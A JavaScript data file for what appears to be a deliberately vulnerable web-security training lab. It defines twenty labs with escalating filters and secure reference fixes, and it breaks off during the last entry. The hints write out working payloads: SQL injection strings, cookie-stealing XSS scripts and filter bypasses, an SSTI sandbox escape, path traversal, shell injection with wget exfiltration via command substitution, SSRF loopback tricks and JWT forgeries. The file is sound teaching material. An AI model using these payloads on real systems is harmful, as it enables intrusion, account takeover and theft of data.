export const SECURITY_LEVELS = {
  LOW: 'low',
  MEDIUM: 'medium',
  HIGH: 'high',
};

export const SECURITY_DESCRIPTIONS = {
  low: { label: 'Low', color: '#44ff44', desc: 'Fewer protections, easier to exploit' },
  medium: { label: 'Medium', color: '#ffaa00', desc: 'Basic security filters enabled' },
  high: { label: 'High', color: '#ff4444', desc: 'Full security protections active' },
  // Unscored, not required for completion — the secure reference build with no
  // known bypass. Launch it to confirm the attack fails and study the fix.
  impossible: { label: 'Impossible', color: '#7c8aa0', desc: 'Secure reference — no known bypass' },
};

// Icons live in js/icons.js (moduleIcon(id)) — SVG, not emoji, so they
// theme with design tokens and render identically across platforms.
export const MODULES = [
  { id: 'auth', name: 'Authentication', desc: 'Beat login, session, and identity checks to become someone you are not.' },
  { id: 'sqli', name: 'SQL Injection', desc: 'Bend a site\'s database queries to read data you were never meant to see.' },
  { id: 'xss', name: 'XSS', desc: 'Smuggle JavaScript into a page so it runs in a victim\'s browser.' },
  { id: 'idor', name: 'IDOR', desc: 'Reach other users\' data and admin-only actions by breaking access control.' },
  { id: 'upload', name: 'File Upload', desc: 'Abuse file uploads to run code or store active content on the server.' },
  { id: 'traversal', name: 'Path Traversal', desc: 'Escape the intended folder to read files elsewhere on the server.' },
  { id: 'cmdi', name: 'Command Injection', desc: 'Slip shell commands into an input the server runs on the operating system.' },
  { id: 'ssrf', name: 'SSRF', desc: 'Make the server fetch internal targets it should never be able to reach.' },
  { id: 'jwt', name: 'JWT', desc: 'Forge JSON Web Tokens to promote yourself to admin.' },
  { id: 'logic', name: 'Business Logic', desc: 'Abuse the rules of commerce — prices, discounts, and race conditions.' },
];

export const LABS = [
  // Authentication
  {
    id: 1,
    module: 'auth',
    title: 'Credential Stuffing',
    scenario: 'CorpPortal — a corporate staff login portal.',
    description: 'Exploit weak passwords via automated login attempts',
    difficulty: 'easy',
    points: 10,
    security: {
      low: { label: 'No rate limit', protections: [] },
      medium: { label: 'Rate limit 10/min', protections: ['rate_limit'] },
      high: { label: 'Rate limit + CAPTCHA', protections: ['rate_limit', 'captcha'] },
      impossible: { label: 'MFA required', protections: ['mfa'] },
    },
    hints: [
      'The site hosts something it should not at /dump.txt — go read it.',
      'Only one @corp.local account reused its leaked password. Find that exact email:password pair.',
      'Log in with that pair, then open the dashboard — the flag is revealed to the victim. Rate limit and CAPTCHA never trigger because your first attempt is the correct one.',
    ],
  },
  {
    id: 2,
    module: 'auth',
    title: 'Session Fixation',
    scenario: 'MailBox — a company webmail client.',
    description: 'Hijack user session via fixed session ID',
    difficulty: 'medium',
    points: 20,
    security: {
      low: { label: 'Session ID trusted from URL', protections: [] },
      medium: { label: 'URL trusted only on /welcome', protections: ['scoped_sink'] },
      high: { label: 'Regenerated, but remember-me reuses it', protections: ['regeneration'] },
      impossible: { label: 'Random token + SameSite=Strict', protections: ['regeneration', 'random_token', 'samesite_strict'] },
    },
    hints: [
      'Your session ID can be set straight from the URL: visit ?SESSIONID=anything and watch your cookie change.',
      'Use the "Share a page with the admin" box to make the admin bot log in while using a session ID you chose. On medium, the URL is only trusted on the /welcome page.',
      'Then reload with that same SESSIONID cookie. On high the session is regenerated on login — ride the remember-me cookie (RMEMBER) instead, which reuses your fixed value.',
    ],
  },

  // SQL Injection
  {
    id: 3,
    module: 'sqli',
    title: 'Basic UNION Injection',
    scenario: 'ShopFront — an online electronics store.',
    description: 'Extract data using UNION SELECT',
    difficulty: 'easy',
    points: 15,
    security: {
      low: { label: 'Raw string concatenation', protections: [] },
      medium: { label: 'Keyword blacklist (bypassable)', protections: ['blacklist'] },
      high: { label: 'Parameterized — but a legacy endpoint isn’t', protections: ['prepared_stmt'] },
      impossible: { label: 'All parameterized, no legacy', protections: ['prepared_stmt', 'no_legacy'] },
    },
    hints: [
      'The product search drops your text straight into a SQL query. Start by typing a single quote \' and see if it errors.',
      'Use UNION SELECT to bolt a second query on. The search returns 2 columns, so your UNION must select 2 columns too.',
      'Pull username, password FROM users — the admin password is the flag. On medium, keywords are stripped once (interleave them: UNunionION). On high the main search is safe — check /robots.txt for a forgotten legacy endpoint.',
    ],
  },
  {
    id: 4,
    module: 'sqli',
    title: 'Blind SQL Injection',
    scenario: 'TrackPoint — a parcel shipment tracker.',
    description: 'Extract data bit by bit without visible output',
    difficulty: 'medium',
    points: 25,
    security: {
      low: { label: 'Boolean oracle — response text differs', protections: [] },
      medium: { label: 'Text hidden, but errors leak', protections: ['error_based'] },
      high: { label: 'Silent — only timing leaks', protections: ['time_based'] },
      impossible: { label: 'Parameterized — no channel at all', protections: ['prepared_stmt'] },
    },
    hints: [
      'The tracking lookup never returns the secret — you can only ask yes/no questions. Inject a boolean like \' OR 1=1-- - and watch the response flip between "found" and "not found".',
      'Ask about the admin password one character at a time: \' OR ascii(substr((SELECT password FROM users WHERE username=\'admin\'),1,1))>77-- -. Binary-search each character. On medium the found/not-found text is gone — force a conditional error instead (CASE WHEN (…) THEN 1/0 ELSE 0 END) and watch for an HTTP 500.',
      'On high even errors are swallowed — the only tell left is time. Use CASE WHEN (…) THEN pg_sleep(0.5) ELSE ... and measure the delay. This is exactly what sqlmap automates: point it at /api/track?code= and let it dump the users table.',
    ],
  },
  {
    id: 5,
    module: 'sqli',
    title: 'Second-Order Injection',
    scenario: 'Rolodex — a company staff directory.',
    description: 'Inject via stored data that executes on retrieval',
    difficulty: 'hard',
    points: 40,
    security: {
      low: { label: 'Stored value read raw', protections: [] },
      medium: { label: 'Escapes only the first quote', protections: ['escaping'] },
      high: { label: 'Name fixed — job title isn’t', protections: ['validation', 'prepared_stmt'] },
      impossible: { label: 'All fields validated + parameterized', protections: ['validation', 'prepared_stmt'] },
    },
    hints: [
      'The profile form is safe on its own — your input is stored exactly as typed (quotes and all). The bug is on the READ path: save a payload, then use “find colleagues” to make the app re-read and concatenate it.',
      'Set your display name to  x\' UNION SELECT username, password FROM staff-- -  then click “Same display name”: the admin’s password rides back as a colleague. On medium the escape only doubles the FIRST quote — start your payload with two quotes:  x\'\' UNION …',
      'On high the display name is validated and read via a bound parameter — dead. But the Job title field was never fixed: put the same UNION payload in the title and click “Same job title”. sqlmap can automate this once you point it at the stored field.',
    ],
  },

  // XSS
  {
    id: 6,
    module: 'xss',
    title: 'Reflected XSS',
    scenario: 'HelpHub — a customer support portal.',
    description: 'Inject script via URL parameters',
    difficulty: 'easy',
    points: 10,
    security: {
      low: { label: 'No encoding — raw reflection', protections: [] },
      medium: { label: 'Strips <script> (non-recursive)', protections: ['blacklist'] },
      high: { label: 'Body encoded — but a JS context isn’t', protections: ['html_encode'] },
      impossible: { label: 'Contextual encoding + CSP + HttpOnly', protections: ['contextual_encode', 'csp', 'httponly'] },
    },
    hints: [
      'The help search echoes your text straight into the results page. Open /search?q=<b>hi</b> and view source — on low your HTML is reflected unescaped. Try <script>alert(1)</script>.',
      'You can’t alert yourself the flag — it lives in a support agent’s session cookie. Steal it: <script>new XMLHttpRequest().open(\'GET\',\'/collect?c=\'+encodeURIComponent(document.cookie));…</script>, then use "Share with Agent" to make the bot open your /search?q= link, and watch the Agent Monitor tab.',
      'On medium the word-for-word <script> tag is stripped once — nest it so a strip rebuilds it: <scr<script>ipt>…</scr<script>ipt>. On high the body is HTML-encoded (dead), but your query is also dropped into an inline var HELP_QUERY = "…" — break out of the JS string with  ";<your code>//  . Impossible encodes every context, adds a CSP, and marks the cookie HttpOnly.',
    ],
  },
  {
    id: 7,
    module: 'xss',
    title: 'Stored XSS',
    scenario: 'Chatter — a community message board.',
    description: 'Persist a script that runs in a moderator’s browser',
    difficulty: 'medium',
    points: 20,
    security: {
      low: { label: 'Stored & rendered raw', protections: [] },
      medium: { label: 'Strips <script> — but case-sensitive', protections: ['blacklist'] },
      high: { label: 'Body encoded — but an inline <script> isn’t', protections: ['html_encode'] },
      impossible: { label: 'Contextual encoding + CSP + HttpOnly', protections: ['contextual_encode', 'csp', 'httponly'] },
    },
    hints: [
      'The board saves your message and a moderator later opens /board to review it. Post a message, open the "moderator\'s board view", and view source — on low your HTML is stored and rendered unescaped. Try <script>alert(1)</script>.',
      'You can’t alert yourself the flag — it lives in the moderator’s session cookie. Steal it: <script>new XMLHttpRequest().open(\'GET\',\'/collect?c=\'+encodeURIComponent(document.cookie));…</script>, then hit "Summon Moderator" so the bot opens the board, and watch the Activity Monitor tab.',
      'On medium the <script> filter is case-sensitive — mixed case slips through: <ScRiPt>…</ScRiPt>. On high the body is HTML-encoded (dead), but the latest message is also concatenated into an inline var __CHATTER__ script — inject a  </script>  to close it and add your own <script>. (Even JSON.stringify wouldn’t save that — it doesn’t escape "<".) Impossible encodes every context, adds a CSP, and marks the cookie HttpOnly.',
    ],
  },
  {
    id: 8,
    module: 'xss',
    title: 'DOM-based XSS',
    scenario: 'Driftpad — a quick note-sharing app.',
    description: 'Payload in the URL #fragment, executed by client-side JS',
    difficulty: 'medium',
    points: 25,
    security: {
      low: { label: 'hash → innerHTML, raw', protections: [] },
      medium: { label: 'Strips <script>/<svg> tags', protections: ['blacklist'] },
      high: { label: 'Handler filter — but runs before decode', protections: ['handler_filter'] },
      impossible: { label: 'textContent sink + CSP + HttpOnly', protections: ['safe_sink', 'csp', 'httponly'] },
    },
    hints: [
      'This note lives in the link’s #fragment, and the /view page’s own JavaScript reads location.hash and does out.innerHTML = it. The fragment is never sent to the server — it’s a DOM sink. Open /view#<b>hi</b> and view source.',
      'innerHTML won’t run a bare <script>, so use an element whose handler auto-fires: <svg onload="…">. Steal the reviewer’s cookie: <svg onload="new XMLHttpRequest().open(\'GET\',\'/collect?c=\'+encodeURIComponent(document.cookie));…">, then use "Share with Reviewer" and watch the Activity Monitor tab.',
      'Medium strips <script>/<svg> tags — switch to a forgotten element: <details open ontoggle="…">. High also strips on…= handlers BUT it filters the still-URL-encoded fragment and decodes afterwards, so URL-encode your payload (onload%3D slips past) and decodeURIComponent revives it. Impossible renders with textContent (never HTML) + CSP + HttpOnly.',
    ],
  },
  {
    id: 9,
    module: 'xss',
    title: 'Filter Bypass XSS',
    scenario: 'Sentinel — a WAF-guarded help center.',
    description: 'Out-encode a homegrown WAF to land a reflected XSS',
    difficulty: 'hard',
    points: 35,
    security: {
      low: { label: 'WAF blocks the <script> keyword', protections: ['blacklist'] },
      medium: { label: 'Blocks <svg>/<img> tags + on…= handlers', protections: ['blacklist', 'handler_filter'] },
      high: { label: 'Handler filter + document/cookie content rule', protections: ['handler_filter', 'content_filter'] },
      impossible: { label: 'Contextual output encoding + CSP + HttpOnly', protections: ['contextual_encode', 'csp', 'httponly'] },
    },
    hints: [
      'Sentinel reflects your search term into the results page at /s?q=…, but a WAF inspects the request first and shows a "🛡 blocked" page if it matches a rule. Search for <b>hi</b> and View Source: on low your HTML is reflected raw. The flag is the support admin’s session cookie — steal it, don’t alert yourself.',
      'On low the WAF only blocks the literal <script> tag, so use a different vector. innerHTML/reflection won’t auto-run a bare <script> in the bot anyway — use an element with an auto-firing handler: <svg onload="var x=new XMLHttpRequest();x.open(\'GET\',\'/collect?c=\'+encodeURIComponent(document.cookie));x.send()">. Report the /s?q=… link and watch the Threat Monitor tab.',
      'Medium adds <svg>/<img> and the pattern on\\w+= to the blacklist — beat it by putting a space before the "=" (HTML allows it): <details open ontoggle ="…">. High keeps that gap but adds a data-loss rule blocking any request that mentions document or cookie. The WAF never HTML-decodes, and browsers DO decode entities inside attribute values, so smuggle the keywords: encodeURIComponent(docum&#101;nt.cooki&#101;) — two encodings stacked (space handler + entity value). Impossible HTML-encodes the reflection (the real fix), adds a CSP and an HttpOnly cookie — nothing parses as a tag.',
    ],
  },

  // IDOR
  {
    id: 10,
    module: 'idor',
    title: 'Horizontal Privilege Escalation',
    scenario: 'Vaultly — a personal document vault.',
    description: "Read another user's documents by changing the object reference",
    difficulty: 'easy',
    points: 15,
    security: {
      low: { label: 'No auth, no ownership check', protections: [] },
      medium: { label: 'Login required — but no ownership check', protections: ['auth_check'] },
      high: { label: 'Ownership checked on id — but not the share ref', protections: ['ownership'] },
      impossible: { label: 'Ownership enforced on every path (session)', protections: ['ownership', 'session_authz'] },
    },
    hints: [
      'Vaultly is a document vault. Sign in with demo / demo123, open "My Vault", and note that each file has a numeric id (yours are 1001, 1003) and a share "reference". The confidential file you want is the executive\'s — id 1007. Use the "Open Document" tab to fetch a document by id.',
      'This is IDOR — the server hands back objects without checking you own them. On low the id endpoint needs no login at all: GET /api/documents/1007 straight from curl. On medium you must be logged in, but ANY account works (authentication ≠ authorization) — log in as demo and request 1007 anyway. Enumerate ids 1001–1010 to see everyone\'s files.',
      "On high the /:id path finally checks ownership (1007 → 403), but the share-ref path was forgotten AND the ref is just base64url of the id. Decode your own file's ref to learn the scheme, then forge the victim's: printf 1007 | basenc --base64url → MTAwNw, and GET /api/documents/ref/MTAwNw. Impossible checks ownership against your session on BOTH paths, so every forged id/ref returns 403.",
    ],
  },
  {
    id: 11,
    module: 'idor',
    title: 'Vertical Privilege Escalation',
    scenario: 'Meridian — a team operations console.',
    description: 'Invoke admin-only functions as a regular member',
    difficulty: 'medium',
    points: 25,
    security: {
      low: { label: 'No role check on admin endpoints', protections: [] },
      medium: { label: 'Role check trusts a client header', protections: ['role_check'] },
      high: { label: 'Session role check — but a legacy route forgot it', protections: ['session_role'] },
      impossible: { label: 'Central RBAC on every privileged route', protections: ['rbac', 'session_authz'] },
    },
    hints: [
      'Meridian is a team console. Sign in with demo / demo123 — you are a "member". Open the Admin Console tab: those endpoints (like /api/admin/settings, which holds the org integration master key) are meant for admins only. Probe them and watch the HTTP status the server returns.',
      'This is vertical privilege escalation — the server fails to check your ROLE on privileged functions. On low there is no role check at all: as a logged-in member, GET /api/admin/settings returns the secrets. On medium a check exists but it trusts the gateway header X-User-Role — set the "Act as" selector to admin (or send -H "X-User-Role: admin") and you are treated as one. Authentication is not authorization, and a role the client can set is no check.',
      "On high the role is checked against your server session, so /api/admin/* returns 403 for a member — but a forgotten legacy route was never guarded. Check /robots.txt: it leaks /api/internal/. GET /api/internal/settings returns the same secrets with no role check. Impossible enforces one central RBAC rule off the session on every /api/admin/ and /api/internal/ route, so forged headers and legacy aliases all return 403.",
    ],
    impossible:
      'A single server-side RBAC pre-handler guards EVERY privileged route (/api/admin/* and /api/internal/*), deriving the role from the trusted session — never from a client header, and with no un-guarded alias. Every escalation attempt returns 403. Lesson: enforce function-level authorization centrally, from the session, on every privileged endpoint — a per-route check you must remember to add will eventually be forgotten.',
  },

  // File Upload
  {
    id: 12,
    module: 'upload',
    title: 'Unrestricted File Upload',
    scenario: 'Snapline — a report-automation portal.',
    description: 'Upload a report template the server evaluates (SSTI), and read its secrets',
    difficulty: 'easy',
    points: 10,
    security: {
      low: { label: 'No validation — templates are evaluated', protections: [] },
      medium: { label: 'Extension blacklist (not case-folded)', protections: ['blacklist'] },
      high: { label: 'Content inspection + vm sandbox', protections: ['content_check', 'sandbox'] },
      impossible: { label: 'Logic-less rendering (no evaluation)', protections: ['no_exec', 'allowlist'] },
    },
    hints: [
      'Snapline renders the report TEMPLATES you upload — a template can interpolate values with ${...}, e.g. ${total}. Sign in with demo / demo123, open Report studio, and drop a template (or use "Paste a template instead"). Notice the response says executed:true — the server EVALUATES what is inside ${...}. So if you put code there, the server runs it. This is Server-Side Template Injection (SSTI). The flag is the server\'s FLAG environment variable — process.env.FLAG.',
      'On low there is no check: upload a template whose body is ${process.env.FLAG} and the rendered report is the flag. On medium an extension blacklist rejects .tmpl/.ejs/.hbs/.js — but it never lower-cases the extension, so upload the same bytes as report.TMPL and it renders. Denylists are leaky; the fix is an allowlist and never evaluating uploads.',
      'On high two defenses stack: content inspection blocks templates whose text contains process/require/constructor/…, and expressions run in a vm sandbox. Beat the filter by never letting the banned words appear literally (build them by concatenation), and escape the sandbox through a host object leaked into it: ${data[\'con\'+\'structor\'][\'con\'+\'structor\'](\'return this.pro\'+\'cess.env.FLAG\')()}. Impossible renders logic-lessly — ${...} is a data-path lookup only, never evaluated — so no payload runs.',
    ],
    impossible:
      'Rendering is logic-less: every ${...} is treated as a data-path lookup (resolved against the report data by key) and is NEVER evaluated as code, so a benign ${total} still works but ${process.env.FLAG} yields nothing. Uploaded files are treated as opaque, untrusted data. In production you would also allowlist accepted types by real content sniffing, store uploads outside any executable/served path with random names, and serve them back only as attachments with X-Content-Type-Options: nosniff. Lesson: validation is defense-in-depth, but the actual fix is to never evaluate an uploaded template — use logic-less templating.',
  },
  {
    id: 13,
    module: 'upload',
    title: 'Content-Type Bypass',
    scenario: 'Pixelvault — an image-hosting site.',
    description: 'Sneak active content past an image upload filter, steal the moderator cookie',
    difficulty: 'medium',
    points: 20,
    security: {
      low: { label: 'No type check', protections: [] },
      medium: { label: 'MIME check (trusts the Content-Type header)', protections: ['mime_check'] },
      high: { label: 'Full file analysis (magic bytes)', protections: ['deep_analysis'] },
      impossible: { label: 'Raster allowlist + inert serving', protections: ['allowlist', 'inert_serving'] },
    },
    hints: [
      'Pixelvault is an image host. Sign in with demo / demo123, upload an image, and use "Report to moderator" — a moderator opens your image at /u/<id> in a real browser. Its uploads are served as active content on the SAME origin, and the moderator holds a session cookie (the flag). If you can upload something that runs as script (HTML or SVG) instead of a picture, it runs in the moderator browser and you can steal document.cookie. Watch the Moderation monitor for what beacons back.',
      'On low there is no type check: upload an .html file with <script>new Image().src="/collect?c="+encodeURIComponent(document.cookie)</script> and report it. On medium the app only accepts image/* — but it trusts the Content-Type you send. SVG is image/svg+xml (passes) AND runs script: upload an <svg><script>…</script></svg> claiming image/svg+xml. Use the "Craft a raw upload" panel to set the Content-Type yourself.',
      'On high the server ignores your claimed type and analyses the real bytes (magic numbers) + serves with nosniff, so forging the header fails — but a genuinely valid SVG is still a recognized image AND still executes, so the same SVG payload works. Impossible allows only raster images (PNG/JPEG/GIF verified by magic bytes), rejects SVG/HTML, and serves every upload as an attachment (application/octet-stream + nosniff) with the moderator cookie HttpOnly — nothing renders and the cookie is unreadable.',
    ],
    impossible:
      'Only raster images (PNG/JPEG/GIF) are accepted, verified by magic bytes — SVG and HTML are rejected. Every upload is served defensively: Content-Disposition: attachment + application/octet-stream + X-Content-Type-Options: nosniff + a sandbox CSP, so the browser never renders it as active content; and the moderator session cookie is HttpOnly, so even a hypothetical script could not read it. Lesson: an SVG is a valid image AND active content, so allow-listing "images" or even verifying the real type is not enough — allow only inert raster types and serve user uploads as downloads, from an isolated origin, with HttpOnly session cookies.',
  },

  // Path Traversal
  {
    id: 14,
    module: 'traversal',
    title: 'Basic Directory Traversal',
    scenario: 'Docket — a document portal.',
    description: 'Escape the document root to read a file that should be off-limits',
    difficulty: 'easy',
    points: 10,
    security: {
      low: { label: 'No validation', protections: [] },
      medium: { label: 'Strips ../ (once)', protections: ['sanitize'] },
      high: { label: 'Strips ../ recursively, then double-decodes', protections: ['sanitize', 'decode_bug'] },
      impossible: { label: 'Canonicalize + confine to the root', protections: ['canonicalize', 'confine'] },
    },
    hints: [
      'Docket is a document portal. Sign in with demo / demo123 and open a document — the reader fetches GET /api/read?path=welcome.txt. The path is not confined to the document folder, so ../ climbs out of it. Check /robots.txt: it mentions a private/ area. The flag lives in a file next to the public docs, at ../private/flag.txt.',
      'On low there is no validation: ?path=../private/flag.txt reads it (and ../../../../etc/passwd works too). On medium the app strips ../ but only once, so nest it: ....//private/flag.txt — removing the inner ../ leaves a live ../.',
      'On high the strip is recursive (....// is fully removed) but the app then decodes the path a SECOND time — a double-decode bug. Double-URL-encode so no literal ../ ever appears for the stripper and the extra decode revives it: ?path=%252e%252e%252fprivate%252fflag.txt. Impossible decodes fully, path.resolve()s, then confines to the root with a trailing separator, so every escape returns 403.',
    ],
    impossible:
      'The path is decoded, canonicalized with path.resolve(), and then confined to the document root by requiring resolved === root || resolved.startsWith(root + path.sep) — with the trailing separator, so a sibling like /docs_private can\'t sneak past a prefix check. Any path that resolves outside the root returns 403. Lesson: never build a file path by concatenating user input; canonicalize first, then verify the result is inside an allowed base (or serve only an allowlist of known files) — stripping ../ is a leaky denylist.',
  },
  {
    id: 15,
    module: 'traversal',
    title: 'Null Byte Bypass',
    scenario: 'Ledgerline — a financial report viewer.',
    description: 'Defeat an appended file extension with a null byte',
    difficulty: 'medium',
    points: 20,
    security: {
      low: { label: 'Truncates at null byte', protections: [] },
      medium: { label: 'Strips nulls, decodes twice', protections: ['strip_null', 'decode_bug'] },
      high: { label: 'Query sanitized, header sink missed', protections: ['sanitize', 'forgotten_sink'] },
      impossible: { label: 'Reject nulls + force extension', protections: ['reject_null', 'allowlist'] },
    },
    hints: [
      'Ledgerline opens reports. Sign in with demo / demo123 and open one — the reader calls GET /api/read?doc=welcome and reads reports/welcome.txt: it APPENDS ".txt" for you. The flag is in a non-report file, secret.cfg (see /robots.txt), so ?doc=secret.cfg becomes secret.cfg.txt (404). You must cut the appended .txt back off.',
      'On low the app truncates the name at the first null byte: ?doc=secret.cfg%00 → the server builds secret.cfg\\0.txt and stops at the null → reads secret.cfg. On medium raw null bytes are stripped (plain %00 dies), but the app decodes again — double-encode it: ?doc=secret.cfg%2500.',
      'On high the ?doc= param is fully decoded and null-stripped (both %00 and %2500 are dead), but a legacy export path reads the name from the X-Report-Name header UNSANITIZED — send header X-Report-Name: secret.cfg%00. Impossible rejects any null byte after full decode, forces the .txt extension, and confines to the reports folder, so secret.cfg is unreachable.',
    ],
    impossible:
      'The input is fully percent-decoded and REJECTED (400) if it contains a null byte — however it was encoded — then the .txt extension is forced and the path confined to the reports folder (and .. is rejected). A .cfg can never be the file that is read. Lesson: appending an extension is not a security control — a truncation trick (null byte) or an alternate input (a forgotten header) defeats it. Reject dangerous input instead of stripping it, cover every entry point, and prefer an allowlist (known report names / a fixed extension) over gluing user input into a file path.',
  },

  // Command Injection
  {
    id: 16,
    module: 'cmdi',
    title: 'Basic OS Command Injection',
    scenario: 'Netcheck — a network host-diagnostics tool.',
    description: 'Run arbitrary commands through a shelled-out diagnostic',
    difficulty: 'medium',
    points: 25,
    security: {
      low: { label: 'Raw shell command', protections: [] },
      medium: { label: 'Strips ; and &', protections: ['blacklist'] },
      high: { label: 'Strips ; & | (forgets newline)', protections: ['blacklist'] },
      impossible: { label: 'No shell (execFile argv)', protections: ['no_shell'] },
    },
    hints: [
      'Netcheck runs nslookup on a host you give it — GET /api/check?host=127.0.0.1 — by SHELLING OUT, so the output is the raw command result. Because your input is glued into a shell command, shell punctuation runs your own commands. The flag is at /tmp/flag.txt (see /robots.txt); make the server run cat /tmp/flag.txt. The web UI URL-encodes your input, so just type the raw payload.',
      'On low there is no filter: host=127.0.0.1;cat /tmp/flag.txt runs nslookup then your cat. On medium ; and & are stripped — use a pipe: 127.0.0.1|cat /tmp/flag.txt (cat with a file arg ignores stdin and prints the file).',
      'On high ; & and | are stripped, but a NEWLINE also separates shell commands and the filter forgot it: send host = 127.0.0.1<newline>cat /tmp/flag.txt (URL-encoded %0A). Impossible uses execFile(\'nslookup\',[host]) with NO shell — the host is one argument, so metacharacters are literal and nothing else runs.',
    ],
    impossible:
      'The secure build runs execFile(\'nslookup\', [host]) — the program and its arguments are passed directly as an argv array with NO shell in between, so ;, |, newlines and $() are just characters in the hostname and are never interpreted. Lesson: the fix for command injection is not escaping or blacklisting metacharacters (a denylist always misses one) — it is removing the shell. Use execFile/spawn with an argument array (or an API that never invokes a shell), and validate a hostname against a strict allowlist.',
  },
  {
    id: 17,
    module: 'cmdi',
    title: 'Blind Command Injection',
    scenario: 'Pulsecheck — a host uptime monitor.',
    description: 'Exfiltrate a secret you cannot see, out-of-band',
    difficulty: 'hard',
    points: 30,
    security: {
      low: { label: 'Blind, no filter', protections: [] },
      medium: { label: 'Strips ; and &', protections: ['blacklist'] },
      high: { label: 'Strips ; & | newline', protections: ['blacklist'] },
      impossible: { label: 'No shell (execFile argv)', protections: ['no_shell'] },
    },
    hints: [
      'Pulsecheck runs nslookup on a host by shelling out, but NEVER shows the output — this is BLIND. POST /api/monitor {host} returns only timing. Confirm you can inject with a delay: host = 127.0.0.1; sleep 5 makes the response take ~5s. The flag is /tmp/flag.txt (see /robots.txt). To read it, exfiltrate out-of-band: an injected wget sends it to the in-lab collector GET /collect?d=…, and the Beacon monitor shows it. The host is a JSON body, so type raw shell characters.',
      'On low, chain a beacon: host = 127.0.0.1; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt) — the flag lands in the Beacon monitor. On medium ; and & are stripped, so chain with a NEWLINE (Shift+Enter) before the wget line.',
      'On high ; & | and newlines are all stripped (every separator), but command substitution still runs a command: 127.0.0.1$(wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)) — wget fires as a side effect. Impossible uses execFile(\'nslookup\',[host]) with NO shell, so nothing is interpreted: no delay, no beacon.',
    ],
    impossible:
      'The secure build runs execFile(\'nslookup\', [host]) — the program and its arguments are passed directly as an argv array with NO shell, so ;, |, newlines, and $() are literal characters in the hostname and never interpreted. There is no timing delay and no beacon. Lesson: blindness changes how you DETECT and EXPLOIT command injection (timing + out-of-band exfiltration) but not how you FIX it — remove the shell (execFile/spawn with an argv array) and validate the host against a strict allowlist. Denylisting separators always leaks (substitution, backticks, the next separator you forgot).',
  },

  // SSRF
  {
    id: 18,
    module: 'ssrf',
    title: 'Internal Service Discovery',
    scenario: 'Linkpeek — a URL link-preview service.',
    description: 'Reach an internal-only service through a URL fetcher',
    difficulty: 'hard',
    points: 25,
    security: {
      low: { label: 'No URL validation', protections: [] },
      medium: { label: 'String-blocks 127.0.0.1', protections: ['blacklist'] },
      high: { label: 'Blocks IPv4 loopback (forgets IPv6)', protections: ['host_check'] },
      impossible: { label: 'Resolve host + block internal IPs', protections: ['dns_resolve', 'allowlist'] },
    },
    hints: [
      'Linkpeek previews a URL by fetching it SERVER-SIDE (POST /api/fetch {url}), so it can reach things your browser cannot. An internal metadata service runs on loopback port 8081 (see /robots.txt) and its /admin/keys holds the flag. Point the fetcher inward: on low, url = http://127.0.0.1:8081/admin/keys. Try http://127.0.0.1:8081/ first — the registry lists its endpoints.',
      'On medium the strings 127.0.0.1 and localhost are blocked, but loopback has other spellings — url = http://0.0.0.0:8081/admin/keys (0.0.0.0 routes to loopback on Linux; 127.1, decimal 2130706433, hex 0x7f000001 also work).',
      'On high the URL is parsed and IPv4 loopback/private hosts are blocked (127.1/decimal/hex get normalized to 127.0.0.1, so they are caught too) — but IPv6 loopback was forgotten: url = http://[::1]:8081/admin/keys. Impossible RESOLVES the hostname and blocks it if the resolved IP is internal (IPv4 and IPv6), so nothing internal is reachable.',
    ],
    impossible:
      'The secure build resolves the hostname to an IP (dns.lookup) and rejects the request if that IP is loopback or private for BOTH IPv4 and IPv6 (127/8, ::1, 10/8, 172.16/12, 192.168/16, 169.254/16 incl. cloud metadata, fe80::/10). String/host-spelling tricks do not help because the actual resolved address is checked. Lesson: validate the RESOLVED address, deny by default (allowlist the destinations the feature really needs), cover every internal range including IPv6, and — for the complete fix — pin the connection to the checked IP to defeat DNS rebinding.',
  },

  // JWT
  {
    id: 19,
    module: 'jwt',
    title: 'JWT Authentication Bypass',
    scenario: 'Keyhole — a token-secured admin console.',
    description: 'Forge an admin JWT by abusing how it is verified',
    difficulty: 'hard',
    points: 30,
    security: {
      low: { label: 'alg:none accepted', protections: [] },
      medium: { label: 'HS256, weak secret', protections: ['signature'] },
      high: { label: 'RS256/HS256 confusion', protections: ['signature', 'rsa'] },
      impossible: { label: 'Pin RS256 + verify + exp', protections: ['pin_alg', 'verify'] },
    },
    hints: [
      'Keyhole logs you in with a JWT (Authorization: Bearer) — three base64url parts header.payload.signature. Your role is "user"; /api/admin/flag needs "admin" (see /robots.txt). Decode your token (the app shows it, or jwt.io). On low the server accepts alg:none: build header {"alg":"none","typ":"JWT"}, payload {"sub":"demo","role":"admin"}, and an EMPTY signature (nothing after the last dot), then send it. The app lets you paste a forged token.',
      'On medium the token is HS256 with a WEAK secret. Crack it offline from your own token against a wordlist (hashcat mode 16500 / jwt_tool) — the secret is s3cr3t — then sign a {role:admin} HS256 token with it.',
      'On high it uses RS256 and publishes the public key at /api/pubkey, but the verifier trusts the token alg and HMACs an HS256 token with the PUBLIC KEY (algorithm confusion). Fetch /api/pubkey and sign an HS256 {role:admin} token using that PEM as the HMAC secret. Impossible pins RS256, verifies with the public key, and rejects none/HS — nothing forges.',
    ],
    impossible:
      'The secure build pins the algorithm to RS256, verifies the signature with the RSA public key, REJECTS alg:none and any HMAC (HS*) algorithm, and checks exp. alg:none is refused; a weak-secret HS256 is refused; an HS256-signed-with-the-public-key token is refused because HS is not allowed at all. Lesson: never let the token choose its algorithm — decide it server-side and enforce an explicit allowlist; verify with the correct key; validate standard claims (exp/iss/aud); keep HMAC secrets long and random and private keys private; use a vetted library configured with an algorithms allowlist.',
  },

  // Business Logic
  {
    id: 20,
    module: 'logic',
    title: 'Price Manipulation',
    scenario: 'Cartflow — an online store checkout.',
    description: 'Break a store checkout with client-trusted prices, an uncapped discount, and a single-use-promo race',
    difficulty: 'hard',
    points: 45,
    security: {
      low: { label: 'Trusts client unitPrice', protections: [] },
      medium: { label: 'Server price, uncapped discount', protections: ['range_check'] },
      high: { label: 'Server-verified; promo redeem race', protections: ['server_verify'] },
      impossible: { label: 'Server-authoritative + atomic redeem', protections: ['server_verify', 'atomic'] },
    },
    hints: [
      'Cartflow gives you 100 store credits; the Vault Pass costs 500 and returns the flag on purchase. Use the Checkout console to craft the POST /api/checkout body. On low the server trusts a price you send: buy the vault with {"itemId":"vault","qty":1,"unitPrice":0}. A price is server data — never a request field.',
      'On medium your unitPrice is ignored and qty must be >= 1, but the discountPercent field has no upper bound: send {"itemId":"vault","qty":1,"discountPercent":100} for 100% off (send more than 100 and the total goes negative). Validate EVERY numeric input against a sane range.',
